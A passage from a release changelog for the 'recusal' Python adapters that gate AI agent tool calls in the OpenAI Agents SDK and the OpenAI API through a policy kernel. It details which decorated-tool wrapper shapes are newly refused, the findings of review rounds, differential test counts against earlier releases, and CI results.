    `test_open_a_restating_wrapper_that_drops_the_run_context`, which held it as gated:
    through `Runner.run` and `Runner.run_streamed` the policy is not asked and nothing of
    the tool runs, for that wrapper and for the one that hands the context on, and a
    pass-through, the reason's advice, is gated and runs as judged.
  - **Newly refused, as an eleventh family, the context-restating wrapper**, stated on the
    page and generated in full by `tools/differential/openai_agents.py` (48 calls: five
    functions that take the run context first, a body that hands the context on and one
    that drops it, the wrapper alone, under a pass-through and over one): refused where a
    place a wrapper that drops the context leaves without a value has a default to run at,
    whatever the body does, and read over a function that gives no parameter a default.
    Refused although it runs correctly: the wrapper that hands the context on, over a
    function that gives a parameter after the context a default. The two causes the kernel
    gives are listed under the family, so a call newly refused for either is not a
    finding, and the stacks over a run context no longer hold the wrapper that drops the
    context as a stated limit. The page's Open item is removed, and the review log's
    follow-up for the kernel is closed.
  - **Measured against 0.2.5**, `python tools/differential/openai_agents.py --summary`,
    beside `recusal` 0.18.2, on Python 3.12.5 beside `openai-agents` 0.24.0 and 0.26.1: no
    finding, the same counts beside each and through both routes. Against the same run of
    0.2.6 beside 0.18.1 (the counts the page stated), 0.2.7 newly refuses 19 rows of the
    table (from 17), 606 calls over a run context (from 494: of the 112 more, 28 ran as
    judged, 18 raised and 66 ran a value no policy judged under 0.2.5) and 832 calls of
    the families (from 796, all 36 of the new family's refused members); the generated
    stacks and the stacks over a positional-only parameter count the same. The page states
    the new counts.
  - **`recusal-openai-agents-mcp` needs no release.** It reaches this package through the
    same six public names, none of which changes. Its declared requirements
    (`recusal>=0.16.0`, `recusal-openai-agents>=0.2.2`) hold beside 0.2.7, and an
    installer that takes 0.2.7 takes `recusal>=0.18.2` with it. An agent that mixes MCP
    servers with function tools gets the reading of whichever `recusal-openai-agents` is
    installed.
  - **Run** on Windows: the nine files of the OpenAI Agents jobs of `ci.yml`: 1871 passed,
    102 skipped, beside `openai-agents` 0.24.0 with `openai` 3.49.0 and beside 0.26.1 with
    `openai` 3.60.0, each on Python 3.12.5 and on Python 3.10.22. The wheels of the
    kernel, of this package and of `recusal-openai-agents-mcp` were built and installed
    without dependencies over the hash-locked environment on Python 3.12.5 and 3.10.22:
    `pip check` is clean, both packages' smoke tests pass from outside the tree, and CI's
    mypy flags are clean on both installed packages. Python 3.11 was not run.
- **`recusal-openai-agents` 0.2.6: the package requires `recusal` 0.18.0 and reads the
  wrappers of a decorated tool through the kernel alone (`judged_parameters`,
  `refusal_reason`). Its own two rules for a wrapper and its own reasons for the kernel's
  refusals are gone; more decorated tools are refused, stated as ten families, two shapes
  0.2.5 stated as open and one it stated as not found among them; and the words of those
  refusals are the kernel's.** The third adapter moved to the one reading of 0.18.0, after
  `recusal-google-adk` 0.2.3 and `recusal-openai` 0.2.4. A PATCH release of the adapter,
  as theirs were. Prepared on `openai-agents` 0.24.0 with `openai` 3.49.0 and on `openai-
  agents` 0.26.1 with `openai` 3.60.0, each shape with a real tool through the SDK's own
  `function_tool`, `Agent` and `Runner`. Not released until its tag says so. It is not
  reviewed: the change as it stands has had no review. A second reading of it as first
  prepared, before this entry was final, found what is marked so below.
  - **The floor is `recusal>=0.18.0`** (0.2.5: `>=0.17.1`). The gate imports
    `judged_parameters`, `refusal_reason` and `POSITION` (besides `detached`, and
    `cache_target` and `UnreadCache` for the walk of its own three questions), and asks
    the kernel's version first, so beside an older kernel it fails at import with an error
    that names the floor.
  - **What the gate hands the kernel, and why.** The call style is `POSITION`, one
    argument leads the judged ones where the SDK's own schema for the tool says its first
    parameter is the run context (`FuncSchema.takes_context`) and none otherwise, and no
    name is left out. The SDK builds the call in `FuncSchema.to_call_args`
    (`agents/function_schema.py`, lines 46 to 89 in `openai-agents` 0.24.0 and in 0.26.1):
    a positional-only or positional-or-keyword parameter by position, in the order of the
    signature, a keyword-only one by keyword, the context parameter left out.
    `function_tool` then calls `the_func(ctx, *args, **kwargs_dict)` or `the_func(*args,
    **kwargs_dict)` (`_on_invoke_tool_impl` in `agents/tool.py`, lines 2824 to 2832 in
    0.24.0 and 2835 to 2843 in 0.26.1).
    `test_the_sdk_calls_a_tool_by_position_with_its_run_context_first`
    (`tests/test_reading_conformance_openai_agents.py`) holds it through `Runner.run` and
    `Runner.run_streamed`, and `test_the_count_of_leading_arguments_follows_the_tool`
    reads the question the gate puts to the kernel.
  - **`by_name` is not asked, which departs from the kernel's design for this route.** The
    registry of `tests/test_adapter_conformance.py` named `by_name=True` for the two
    Agents SDK routes, for the variadic parameter this gate refuses. `by_name` asks three
    more questions with it (a positional-only parameter, an annotation outside the
    kernel's supported data types, a default outside the JSON domain), and each would
    refuse tools 0.2.5 gates and the package page lists as gated: a `Literal`, `Any`, a
    parameter with no annotation, a union, an `Annotated` description,
    `Field(default_factory=list)` and a positional-only parameter of a plain function.
    This gate judges the values the SDK prepared, after the SDK validated them against the
    parameter model it generated, so it has no need of those three. So the registry now
    names `by_name` False for both routes, and the gate keeps its own refusal of a
    variadic parameter (`_judged_names`, unedited, which reads the kinds of the signature
    the SDK's schema keeps of the tool).
    `test_what_asking_by_name_would_refuse_is_read_and_judged_as_the_sdk_prepares_it`
    holds both halves for seven tools, and
    `test_a_variadic_parameter_is_refused_by_the_gates_own_rule` the refusal.
  - **Removed from the package**, each now the kernel's: the rule for a wrapper that takes
    other parameters than the tool declares (the level check of `_wrapper_refusal`), the
    rule for a method or a positional `functools.partial` over a wrapper of a function
    whose leading parameter is not named `self` or `cls` (`_kept_receiver`), the mapping
    of each class the kernel raises to a reason (`_unread_reason`), the look at an object
    Python shows no signature for (`_opaque_decorator`), and the reason texts for the
    kernel's refusals with the note that came before the kernel's text (`_KERNEL_ADVICE`,
    `_OPEN_DISPATCH`, `_PROXIED_CALLABLE`, `_HIDDEN_WRAPPER`, `_UNREAD_CACHE`,
    `_BOUND_ARGUMENT_KEPT`, `_KEPT_RECEIVER`, `_DECLARED_SIGNATURE`, `_OPAQUE_DECORATOR`).
    The gate no longer imports a class of the kernel's refusals but `UnreadCache`.
    `tests/test_adapter_boundary.py` drops 10 of this package's transition entries with
    the code they allowed (nine dated 0.18.0, and the one of `_opaque_decorator`, dated
    0.19.0) and 4 pinned functions, and
    `test_the_third_adapter_to_move_reads_a_tool_for_three_questions_and_a_variadic_parameter`
    holds what is left.
  - **Kept, and why.** `_parameter_fields`, 0.2.5's reading of the parameter model through
    the SDK's own decoder: it reads the SDK's model, not the tool, and stays a pinned
    framework entry, unedited. The walk of the gate's own three questions (a
    single-dispatch function, a `functools.partialmethod`, a weak proxy; `_steps` and the
    functions under it), which decision D7 of the kernel's design leaves to the later
    MINOR: transition entries dated 0.19.0, no line of code edited (one sentence of the
    docstring of `_steps` names the function that now refuses what it raises, and its
    pinned hash changes for that). And `_judged_names` with `_VARIADIC`, for the variadic
    refusal and for naming the values the SDK prepared by position and by keyword:
    inventoried under 0.18.0 and dated 0.19.0 here, since the kernel of 0.18.0 asks the
    variadic question only together with three this gate must not ask. The review log
    records it as a follow-up for the kernel.
  - **New: the function is held to the SDK's schema.** The values are named by the schema
    the SDK built when the tool was made, and the kernel's verdict is about the function
    as it stands when it is asked. 0.2.5 held every level the walk read to the SDK's
    signature by its own rule; the kernel holds them to the signature the tool shows now.
    So the gate holds the two to each other: the parameters the kernel gives must be, name
    for name and in order, the ones the SDK passes a value for, or the tool is refused
    with a reason of the gate's own (a function whose `__wrapped__` is pointed at a
    function of other parameters after the tool was made;
    `test_a_function_that_shows_other_parameters_than_the_sdk_built_its_schema_from`). The
    kernel returns names and defaults and no kinds, so a kind is held another way: on
    every call the gate builds the signature of the function as it stands with
    `inspect.signature`, the call `function_schema` built the kept one with (no
    annotation is evaluated and no model built), and compares it with the one the tool's
    schema keeps, whole, reading no parameter of either (`_schema_changed`, a new pinned
    framework entry of the boundary lock). A function whose `__wrapped__` is pointed,
    after the tool was made, at one that takes a parameter keyword-only is refused, as
    0.2.5 refused it
    (`test_a_function_that_changes_a_kind_after_the_tool_was_made_is_refused`). The
    comparison of names alone, as this change was first prepared, read that tool; the
    SDK's call by position then raised a `TypeError` and nothing ran. The differential's
    watch of the tests' own tools found it once the test was written. It is asked of a
    function, a method or a built-in; of a callable object the SDK builds its schema from
    an adapter of its own, and a kind changed on one after the tool was made is not held.
  - **Refusals the gate words itself**, disclosed on the page: that the tool was not built
    by `function_tool`; a variadic parameter; a parameter type, a default or a default
    factory the SDK prepares only by running the tool's code; a mapping's key type; a
    parameter model that cannot be read; the three questions (a single-dispatch function,
    a partialmethod, a weak proxy), a callable they cannot be asked of, and more callables
    than they are asked of; an invoker that exposes no function; and a function that shows
    other parameters than the SDK built its schema from. Every other refusal of a
    decorated tool is `refusal_reason`'s, whole and alone. Three of the gate's own
    questions the kernel answers too; where only the kernel finds one (a dispatcher, a
    partialmethod, a weak proxy behind something the gate's walk does not reach), the
    reason is now the kernel's and no longer the gate's.
  - **Newly refused, as ten families**, each stated in one place on the page and generated
    in full by `tools/differential/openai_agents.py`, which counts as a finding a member
    that is not as the page says: a restating wrapper (a default that is not the
    function's own; over a method that gives a parameter a default, also one that restates
    the method's parameters exactly); a held wrapper that takes the object as `self`, in
    the decorator's closure or a module global its code names; a held object whose
    `__call__` is not a plain method, on a method, on a function that takes the run
    context, or over a class-based decorator; a held count past about 512 on a method or
    on a function that takes the run context; a named partial that binds a value by
    position; a held `functools.wraps` helper that takes the run context under the
    function's name for it and names the function's parameters after it, called or only
    named; under a method decorator that keeps the object, a held `functools.wraps`
    wrapper that names the method's parameters; a `functools.wraps` helper that a
    pass-through method decorator holds, calls or only names, and that takes the object as
    `self` or names the method's parameters; a method with a positional-only parameter
    after the object, under a decorator that takes the object by name or under
    `functools.lru_cache`; and a function that takes the run context where no position can
    fill it (`*ctx`). The first four are generated by `tools/differential/openai.py`,
    member for member as `recusal-openai`'s page states them, and what that page says of
    each member holds here for every member the SDK makes a tool of.
  - **Found by a second reading of the change as first prepared**, and answered: a method
    with a positional-only parameter, under a decorator that takes the object by name or
    under `functools.lru_cache`, is newly refused although it runs correctly and was not
    stated; a function that takes the run context as `*ctx` is newly refused for a cause
    the page did not list; a restating wrapper that drops the run context is gated and
    runs every judged value one place off, in 0.2.5 too, and was not stated; a helper a
    method decorator only names, or names for another function, was stated for the run
    context and not for a method; the page said nothing of the SDK's `on_tool_start`
    hooks, which run after the guardrail; the differential told a cause by the words up to
    the first comma of its reason, which the kernel's four rules for a method's object
    share; and it called one row of the table with no arguments, which do not validate, so
    that neither gate read it. The last three families above are the first, the second and
    the fourth of these, each with a generated grid; the positional-only parameter also
    has a set of generated stacks of its own (two functions under every stack of one and
    two decorators). The restating wrapper that drops the run context is stated under
    Open, held by `test_open_a_restating_wrapper_that_drops_the_run_context`, generated in
    the stacks over a run context as a stated limit, and recorded for the kernel. The page
    says where the gate sits among the SDK's hooks, and that a hook which rewrites the
    call fails closed while one that edits the SDK's private pinned invocation is outside
    what the gate holds, as before 0.2.6
    (`test_a_hook_that_rewrites_the_call_after_the_guardrail_runs_nothing`). The
    differential now tells a cause by the first sentences of the kernel's reason, matched
    whole, so each of the kernel's rules is a cause of its own, and calls that row of the
    table with arguments that fill it. No tool that 0.2.5 refused was found read, and no
    difference in what is judged.
  - **A test of `recusal-openai-agents-mcp` no longer counts a finalizer's lines.**
    `lines_run` in `tests/test_openai_agents_mcp_gate.py` counts the lines of Python a
    schema check runs, and a cyclic collection that fell inside the call ran the
    finalizers of what other tests had left behind and counted their lines. The helper now
    collects first and holds the collector off while it counts. The package is not
    changed.
  - **Closed, each stated as open or as not found up to 0.2.5**, which gated it: a method
    decorator that names the method's parameters and passes them on without the object
    (`def method(self, sql, force=False): return m(sql, force)`), which ran every judged
    value one place off (judged `sql="S"`, `force=True`; ran `self="S"`, `sql=True`,
    `force=False`); a method decorator that keeps the object and calls a held wrapper
    whose leading place has the method's name, which ran the same; and a wrapper with a
    parameter of its own handed in as the argument a named `functools.partial` binds,
    whose parameter ran at its default. Each is held by a test named `test_closed_` in
    `TestStatedLimits`. And the reason for a callable the walk cannot read, which named an
    exception class alone ("cannot be inspected (ValueError)"), now says what could not be
    read and what to register, in the kernel's words, and passes on none of the words
    raised.
  - **Refused although it runs correctly**, newly: the members of the ten families that
    hand everything on. The page lists each with what to write instead. Two pieces of
    advice of earlier pages no longer give a gated tool, and the page says so: a held
    wrapper that takes the object under the method's own name and hands it on (the
    kernel's text for a held wrapper under another name still advises it; take the object
    in `*args` with the rest), and, under a decorator that keeps the object, a held
    wrapper with no parameter of its own that names the method's parameters (0.2.5's own
    reason advised it; give it `*args, **kwargs` alone).
  - **Measured against 0.2.5** by `python tools/differential/openai_agents.py --summary`,
    which reads the released gate out of git at the tag `recusal-openai-agents-v0.2.5` and
    puts each call to both gates on a fresh tool, through `Runner.run` and through
    `Runner.run_streamed`, beside `recusal` 0.18.1: the 55 rows of the kernel's shared
    table of decorator shapes, 210,600 calls of generated stacks of one to three
    decorators (36 decorators over 9 functions, each called with every parameter given and
    with a default left out), 14,448 calls of stacks of one and two decorators (42
    decorators) over 4 functions that take the SDK's run context first, 5,328 calls of
    stacks of one and two decorators over 2 functions with a positional-only parameter,
    4,250 calls of the ten families above (1,224 of the restating wrappers, 1,386 of the
    held wrappers, 264 of the held objects, 24 of the held counts, 712 of the named
    partials, 264 of the held context helpers, 120 of the kept objects, 132 of the held
    helpers, 108 of the positional-only parameters and 16 of the context places), and
    every tool the adapter's own test files put to the gate. Refused by 0.2.5 and read by
    0.2.6: 0 in every set, beside both SDK versions. Read by both and judged otherwise,
    run otherwise than before, or run otherwise than on an agent that is not gated: 0.
    Read by both and running a value no policy judged outside the limits the page states:
    0. Newly refused for a cause the page does not list: 0. Every count is the same
    through both routes. Beside `openai-agents` 0.24.0, 0.2.6 newly refuses 17 rows of the
    table (9 ran as judged, 1 raised and 7 ran a value no policy judged under 0.2.5),
    17,656 of the generated calls (3,230 ran as judged, 2,446 raised and 11,980 ran a
    value no policy judged), 494 of the calls over a run context (190 ran as judged, 70
    raised and 234 ran a value no policy judged), 394 of the calls over a positional-only
    parameter (104 ran as judged, 22 raised and 268 ran a value no policy judged) and 796
    of the calls of the families (414 ran as judged, 256 raised and 126 ran a value no
    policy judged). Read by both: 15 rows, 3,286 generated calls, 416 calls over a run
    context, 160 calls over a positional-only parameter and 1,522 calls of the families.
    The SDK makes no tool of 4 rows, 11,552 generated calls, 688 calls over a run context,
    296 calls over a positional-only parameter and 456 calls of the families, which reach
    neither gate. Beside `openai-agents` 0.26.1, 0.2.6 newly refuses 17 rows of the table
    (9 ran as judged, 1 raised and 7 ran a value no policy judged under 0.2.5), 17,656 of
    the generated calls (3,230 ran as judged, 2,446 raised and 11,980 ran a value no
    policy judged), 494 of the calls over a run context (190 ran as judged, 70 raised and
    234 ran a value no policy judged), 394 of the calls over a positional-only parameter
    (104 ran as judged, 22 raised and 268 ran a value no policy judged) and 796 of the
    calls of the families (414 ran as judged, 256 raised and 126 ran a value no policy
    judged). Read by both: 15 rows, 3,286 generated calls, 416 calls over a run context,
    160 calls over a positional-only parameter and 1,522 calls of the families. The SDK
    makes no tool of 4 rows, 11,552 generated calls, 688 calls over a run context, 296
    calls over a positional-only parameter and 456 calls of the families, which reach
    neither gate. The test files: beside 0.24.0, 1,574 checks of a tool: 1,003 read by
    both, 461 refused by both, 110 newly refused, in 52 tests (18 of them, in 7 tests,
    while the test had replaced a name of the gate's module, which forces the refusal),
    and none left out of the comparison; beside 0.26.1, 1,574 checks of a tool: 1,003 read
    by both, 461 refused by both, 110 newly refused, in 52 tests (18 of them, in 7 tests,
    while the test had replaced a name of the gate's module, which forces the refusal),
    and none left out of the comparison. `tests/test_differential_openai_agents.py` runs
    the short form in the OpenAI Agents jobs of `ci.yml` and the OpenAI Agents rows of
    `compat.yml`, which now fetch every tag; the full run is
    `RECUSAL_DIFFERENTIAL_FULL=1`.
  - **The adapter layer of the reading conformance suite**
    (`tests/test_reading_conformance_openai_agents.py`): each of the 55 rows of the shared
    table through a real `FunctionTool` on a real `Agent`, through `Runner.run` and
    `Runner.run_streamed` (34 refused with the kernel's reason, when the agent is built
    and call by call; 11 run with exactly what the policy saw; 4 stated limits with the
    outcome the table names by position; 4 the SDK makes no tool of; 2 refused by the
    gate's own rule for a variadic parameter). And thirteen ways to bind a synthetic
    secret (`tests/conformance/bindings.py`) through the audited gate: no reason, no text
    the model reads and no audit entry holds it (2 read, 4 refused by the kernel, 2 by the
    gate's own reasons, 5 the SDK makes no tool of).
  - **`recusal-openai-agents-mcp` needs no release.** It reaches this package through six
    public names (`gate_tools`, `refusal`, `settings_reason`, `shared_name_reason`,
    `tools_gated`, `unjudgeable`), none of which changes, and takes `detached` alone from
    `recusal.invocation`. Its declared requirements (`recusal>=0.16.0`,
    `recusal-openai-agents>=0.2.2`) hold beside 0.2.5 and beside 0.2.6; an installer that
    takes 0.2.6 takes `recusal>=0.18.0` with it. Its tests and its wheel's smoke test pass
    beside 0.2.6 (below). An agent that mixes MCP servers with function tools gets the
    reading of whichever `recusal-openai-agents` is installed, so the ten families are
    refused there too beside 0.2.6.
  - **Run** on Windows: the nine files of the OpenAI Agents jobs of `ci.yml` (the seven
    they ran before, `tests/test_reading_conformance_openai_agents.py` and
    `tests/test_differential_openai_agents.py`, whose short form of the comparison is
    among them): 1864 passed, 102 skipped, beside `openai-agents` 0.24.0 with `openai`
    3.49.0 and beside 0.26.1 with `openai` 3.60.0, each on Python 3.12.5 and on Python
    3.10.22. The whole suite on Python 3.12.5 beside 0.24.0: 7556 passed, 1638 skipped.
    `ruff check`, `ruff format --check` and `mypy` are clean. The wheels of the kernel, of
    this package and of `recusal-openai-agents-mcp` 0.2.1 were built and installed without
    dependencies over the hash-locked environment on Python 3.12.5 and 3.10.22: `pip
    check` is clean, both packages' smoke tests pass from outside the tree, and CI's mypy
    flags are clean on both installed packages. Python 3.11 was not run. The differential
    makes every tool with the default `strict_mode` of the SDK and runs it without an
    approval; `strict_mode=False` and `needs_approval` are not measured in it (the
    adapter's own test files use both).
  - **Not done, recorded in the review log for the kernel**: the variadic question alone;
    a restating wrapper that drops the run context, which the kernel refuses over a method
    and reads over a leading argument; a decorated method with a positional-only
    parameter, refused although it runs correctly; the kernel's advice for a held wrapper
    under another name, which its own rule then refuses; the wording of one held refusal
    ("in the place where the tool declares `self`"); and the limits the page states as
    open. Nothing of the kernel changes here.
- **`recusal-openai` 0.2.4: the package requires `recusal` 0.18.0 and reads a decorated
  tool through the kernel alone (`judged_parameters`, `refusal_reason`). Its own rule,
  its own binding of the arguments and its own reasons are gone; more decorated tools
  are refused, stated as five families, one shape 0.2.3 stated as open among them
  where its decorator holds the wrapper in its closure or a module global; and
  the words of every refusal for a decorated tool are the kernel's.** The second
  adapter moved to the one reading of 0.18.0, after `recusal-google-adk` 0.2.3. Prepared
  on `openai` 3.49.0, each shape with a real tool through `gate_function_calls` and
  `gate_tool_calls` over objects the SDK validated. Run locally on Python 3.12 and 3.11;
  the lane's CI jobs run Python 3.10 and 3.12, and 3.10 was not run locally. Not
  released until its tag says so. Two reviews, of the change as first
  prepared (commit `f618089`) and of it with the first review answered (commit
  `f461bfb`), found what is marked so below; the change as it stands has not been
  reviewed.
  - **The floor is `recusal>=0.18.0`** (0.2.3: `>=0.17.1`). The gate imports
    `judged_parameters`, `refusal_reason` and `KEYWORD` (besides `detached` and
    `json_data`), and asks the kernel's version first, so beside an older kernel it
    fails at import with an error that names the floor.
  - **What the gate hands the kernel, and why.** The call style is `KEYWORD`, no
    argument leads the judged ones (`leading=0`), no name is left out, and
    `by_name=True`, since 0.2.3 asked `unsupported_signature` of the tool's parameters
    first. On this path the SDK runs nothing: in `openai` 3.49.0 a function call reaches
    the loop as data, its arguments one JSON text
    (`ResponseFunctionToolCall.arguments: str`,
    `openai/types/responses/response_function_tool_call.py`; `Function.arguments: str`,
    `openai/types/chat/chat_completion_message_function_tool_call.py`). The gate decodes
    the text and calls the tool itself, `func(**invocation)` in `_judge`, the one call
    of a tool in the package. `test_the_gate_calls_a_tool_by_keyword_and_passes_nothing_by_position`
    (`tests/test_reading_conformance_openai.py`) holds it through both entry points:
    nothing by position but the object of a method, every judged value by keyword. The
    SDK's own runner of registered functions (`openai/lib/responses_tool_runner.py`,
    which calls `execute` with one dict) is another path, which this gate is not on; the
    page says so and `tests/test_compat_openai_api.py` pins it.
  - **Removed from the package**, each now the kernel's: the rule for a method's object
    past a wrapper that names a positional parameter (`_kept_object_reason`,
    `_bound_past_a_wrapper`, with `_steps`, `_view`, `_written`, `_a_named_cache`,
    `_binds`, `_positional`, `_variadic` and `_UnreadUnbound`), the binding of the
    arguments to the tool's signature (`inspect.signature(...).bind` and
    `apply_defaults` in `_judge`), and every reason text for a refusal of the walk
    (`_walk_reason`, `_signature_reason`, `_declared_reason` and the texts they chose
    from). `_gate.py` is 1,062 lines, from 1,629. `tests/test_adapter_boundary.py` drops
    this package's 26 transition entries dated 0.18.0 and 9 pinned functions.
  - **Kept, and dated honestly.** Two functions still read a tool, for how it is
    declared and not for what a call to it runs with, both for this gate's own
    synchronous call: `_declared` (an `async def` tool and a generator function are
    refused before the policy runs) and `_cached` (a list or an object handed to a
    `functools.lru_cache` is). Neither is edited. The kernel of 0.18.0 answers neither
    question, so both stay as transition entries of the boundary test, dated 0.19.0.
    `_declared` was inventoried under 0.18.0; it is no copy of a rule, a reason or a
    completion of values, which is what 0.18.0 moved, and its date is corrected to
    `_cached`'s (`test_the_second_adapter_to_move_reads_a_tool_only_for_how_it_is_declared`).
  - **How a default reaches the tool is unchanged.** 0.2.3 passed every default into
    the call (`apply_defaults`), a `None` too, and so does 0.2.4, from the defaults the
    kernel gives: the default object itself, as Python would pass it, by keyword. What
    the policy saw is, name for name and type for type, what the function receives
    (`test_the_policy_sees_what_the_function_receives_omitted_defaults_included`,
    `test_a_default_reaches_the_function_as_the_object_it_declares`). What that costs
    is unchanged too, and is now stated on the page: a wrapper whose body asks whether a
    parameter was left out always finds it, and a function behind
    `pydantic.validate_call` that declares `region: str = None` is passed the `None` and
    raises a `ValidationError` after the policy allowed the call
    (`test_a_function_that_validates_what_it_is_passed_is_passed_its_default`). No
    other callable receives the arguments.
  - **Worded by the gate, and disclosed.** Seven refusals for a tool are this gate's own
    texts and not `refusal_reason`'s, each about the gate's own call or the model's
    arguments and not about what a call reaches: the two for a tool declared async or
    as a generator, the one for a cached tool handed a list or an object, "arguments do
    not bind to the tool (...)", "the invocation cannot be copied as JSON data for the
    policy", "unknown tool", and the one for a tool whose own code raises while the gate
    asks how it is declared (below). The page lists them.
  - **A tool whose own code raises while it is read refuses one call, not the turn.**
    Found by the review of `f618089`. The gate asks how a tool is declared before it
    asks the kernel, and Python's check asks the tool for an attribute, which a
    callable object can answer with a `__getattr__` of its own. Where that raised
    anything but `AttributeError`, the exception left `gate_function_calls` and
    `gate_tool_calls` with the application's own words and took the whole turn with
    it, in 0.2.3 too, though the page said that an error raised while a tool is read
    refuses that one call. It failed closed, and the text went only to the
    application. Now that call is refused before the policy is asked, with a fixed
    reason that holds no word of what was raised and not its class, the calls beside
    it are judged and run, and the audit entry holds none of it
    (`test_a_tool_whose_own_code_raises_while_it_is_read_refuses_that_one_call`).
    The review of `f461bfb` found one question left outside that guard: whether the
    tool is a cache was asked again after the kernel's reading, so a tool that shows
    its class through a property which raises on a late question still raised out of
    the gate. The three questions are now asked together, under the one guard, before
    the kernel reads the tool, and the tool is not asked again before it is called
    (`test_a_tool_whose_own_code_raises_at_any_question_refuses_that_one_call`, which
    raises on each question in turn). The reason names a cache with the other two.
  - **Newly refused, stated as five families.** The reviews of `recusal-google-adk`
    0.2.3 found, round after round, a newly refused shape its page did not list. So the
    page states what the kernel's rules add as families, each in one sentence, and
    `tools/differential/openai.py` generates each family in full and fails on a member
    that is not as its sentence says (`family_not_as_stated`), and on a call newly
    refused for a cause the page does not list. A restating wrapper (a `functools.wraps`
    wrapper with a signature of its own and no `*args` or `**kwargs`) is read only
    where it takes every parameter of the function in the function's order and kind
    and gives none a default the function does not give it, and, over a method, only
    where besides the method gives no parameter a default. A held wrapper that names
    the method as `__wrapped__`, takes the object by name and is held in its decorator's
    closure or in a module global the code names is refused whatever else it takes,
    whether it hands the object on or drops it. A held object named with
    `functools.update_wrapper` whose `__call__` is not a plain method is refused where
    an argument is bound on the way. A held count: a decorator whose code names more
    callables than the kernel reads in one walk (about 512) is refused where an
    argument is bound on the way, and read over a plain function. A named partial (one
    that carries `__wrapped__`, and is the tool or what a wrapper names as what it wraps)
    is read, where it binds nothing, as what it is of is read (generated here: a plain
    function and a bound method), and refused where it binds a value: the decorator
    written `functools.wraps(f)(functools.partial(helper, f))`, which 0.2.3 read to the end, is
    refused. The page lists the members of each family that run correctly, with what
    to write instead. The review of `f618089` found three of these sentences to say
    more than was so, each for shapes the grids did not generate: "more than 512
    callables" is untrue of a plain function with nothing bound on the way; "every
    partial that is not named" and "every partial of a method" are untrue of a partial
    a pass-through holds in its closure and of a partial of a bound method; and a held
    wrapper "not named with `functools.wraps`" is refused where `__wrapped__` is set by
    hand. The sentences are corrected, and the grids now generate a held count (over a
    function, a method and under a class-based decorator), a held wrapper named by hand
    and one kept in an attribute of an object, a partial of a bound method and a partial held by a pass-through. The review of
    `f461bfb` found the named-partial sentence still to take in partials the rule does
    not ask about, since the kernel's rule keys on `__wrapped__`: a partial given the
    function's annotations by hand, and one that a wrapper carrying those annotations
    points its `__wrapped__` at, are read, under 0.2.3 as under 0.2.4, a value they
    bind by position run and not judged, and a helper that names the function's
    parameters free to hand them on in other places. The sentence is scoped to a
    partial that carries `__wrapped__`; a partial as it stands is said to be refused
    for showing no annotations; both shapes are generated with the family, stated
    under Open and recorded as a kernel follow-up. And the held count is worded as
    what the kernel counts: closure cells and the names in the code.
  - **One shape 0.2.3 stated as open is closed, where the kernel finds the held
    wrapper**: a held `functools.wraps` wrapper that takes the object as `self`, names
    the method's parameters and drops the object, under a pass-through, which 0.2.3
    gated and which ran every judged value one place off, is refused where its
    decorator holds it in its closure or in a module global its code names. Found by
    the review of `f618089`, which the first wording did not say: kept anywhere else (an
    attribute of an object, a dict, a tuple, a function's or a module's attribute, a
    `functools.partial` in the closure) it is read as under 0.2.3 and runs the same one
    place off, and so does the same held wrapper that names nothing as `__wrapped__`
    (`held-without-wraps` in the kernel's shared table). The page says both under Open,
    with a third limit the review found: a `functools.partial` that a pass-through
    holds and does not name is read whatever it binds, and a value it binds for a
    helper's own parameter runs unjudged, as under 0.2.3.
  - **The adapter layer of the reading conformance suite** for this package:
    `tests/test_reading_conformance_openai.py` drives each of the 55 rows of the shared
    table through both entry points: 41 are refused with the kernel's reason, word for
    word, 9 run with exactly what the policy saw, 3 raise a `TypeError` with nothing
    run, and 2 are stated limits of the table. No row is one the SDK raises for first.
    The thirteen ways to bind a synthetic secret move to `tests/conformance/bindings.py`,
    one table for every adapter, and are driven through the audited loops: no reason,
    no text the model reads and no audit entry holds the secret.
  - **Measured against 0.2.3.** `python tools/differential/openai.py --summary` compares
    the released gate (read out of git at the tag `recusal-openai-v0.2.3`) with this
    one, on the kernel of this checkout, through `gate_function_calls` and
    `gate_tool_calls`, each call on a fresh tool with what the tool then ran: the 55
    rows of the shared table, 210,600 calls of generated stacks (36 decorators over 9
    functions), 3,580 calls of the five families, and the calls the adapter's own test
    files make to the gate. Every number here is from one run of that command. Refused
    by 0.2.3 and read by 0.2.4: 0 in every set, through both entry points. Read by both
    and judged otherwise, run otherwise than before, or called otherwise than judged: 0.
    Newly refused: 10 rows of the table (6 ran as judged, 1 raised and 3 ran a value no
    policy judged under 0.2.3), 7,720 of the generated calls (1,832 ran as judged, 3,194
    raised and 2,694 ran a value no policy judged), 776 of the calls of the families
    (374 ran as judged, 324 raised and 78 ran a value no policy judged), and 58 of the
    2,550 calls the adapter's own test files make to the gate, in 45 tests; 28 of those
    calls, in 16 tests, are refusals the tests force, by replacing what the gate asks
    the kernel with or what it copies the invocation with, of tools the gate reads,
    which leaves 30 calls of decorators that are newly refused as they stand. 1,206 more
    calls are not compared: 1,194 are of a tool that counts the questions it is asked
    and raises on one of them, about which no second gate can be asked, and for the
    other 12 the released gate raises (a tool whose own code raises while it is read).
    Every count is the same through both entry points. The SDK has no setting that
    changes how arguments reach a tool on this path, so none is measured both ways.
    `tests/test_differential_openai.py` runs the short form in CI.
  - **A lane of its own.** The package's tests ran in the OpenAI Agents jobs. They now
    run in two jobs of their own, `OpenAI API example (Python 3.10)` and `(Python
    3.12)`, which install the OpenAI SDK and no other framework
    (`requirements/adapter-openai.txt`) and fetch every tag for the differential, and
    in two rows of the weekly `compat.yml`. `tests/test_compat_openai_api.py` is the
    lane's surface probe. CONTRIBUTING's table of required checks lists both, and the ruleset gains both
    contexts when this lands.
  - **The review scripts follow.** `tools/review/openai/mutate.py` drops the mutations
    of the code that is gone and adds ones for the new lines, the guard on the questions
    about how a tool is declared among them: 160 mutations, all caught.
  - Kernel follow-ups are recorded in `docs/REVIEW-LOG.md` as not done; nothing of the
    kernel changes here.
- **`recusal-google-adk` 0.2.3: the package requires `recusal` 0.18.0 and reads a
  decorated tool through the kernel alone (`judged_parameters`, `refusal_reason`). Its
  own rules, its own reading of defaults and its own reasons are gone; every judged
  value is written into the call the ADK makes; more decorated tools are refused, three
  shapes 0.2.2 stated as open among them; and the words of every refusal for a
  decorated tool are the kernel's.** The first adapter moved to the one reading of
  0.18.0. Prepared on `google-adk` 2.14.0 and Python 3.12.5, each shape with a real tool
  run through a real agent, on the callback route and the plugin's. Not released until
  its tag says so. Four reviews of the change while it was prepared, of commits
  `4805c82`, `45d05d0`, `f0fe584` and `dbd4258`, and a check of `b0c07fd`, found what
  is marked so below; the change as it stands has not been reviewed.
